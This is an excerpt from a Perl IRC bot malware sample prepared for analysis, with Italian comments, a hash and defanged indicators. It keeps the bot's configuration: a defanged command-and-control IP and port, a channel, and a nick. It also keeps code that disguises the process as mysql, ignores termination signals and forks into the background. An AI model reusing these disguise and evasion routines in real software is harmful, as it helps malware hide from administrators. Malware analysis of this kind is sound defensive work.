# Configurazione
# Estratto per analisi dal campione SHA-256
# 707773343261488cb5b754d9831bb24f183cbc11753a7cadac520ea41577ffb5
# NON eseguibile: rete, shell, eval e attacchi sono rimossi; IOC defanged.
die "estratto non eseguibile\n";

my $processo = '/usr/sbin/mysql';
my $linas_max='10';
my $sleep='5';
my $cmd="";
my $id="";
############################################
my @adms=("w");
my @canais=("#x2");
my $chanpass = "!";
$num = int rand(99999);
my $nick = "LINUX" . $num . "";
my $ircname ='LINUX';
chop (my $realname = 'id; uname -a');
$servidor='210.143.111[.]146' unless $servidor;
my $porta='3303';

# righe 22-37: ignora i segnali, rinomina il processo e va in background
$SIG{'INT'} = 'IGNORE';
$SIG{'HUP'} = 'IGNORE';
$SIG{'TERM'} = 'IGNORE';
$SIG{'CHLD'} = 'IGNORE';
$SIG{'PS'} = 'IGNORE';
$0="$processo"."\0"x16;;
my $pid=fork;
exit if $pid;
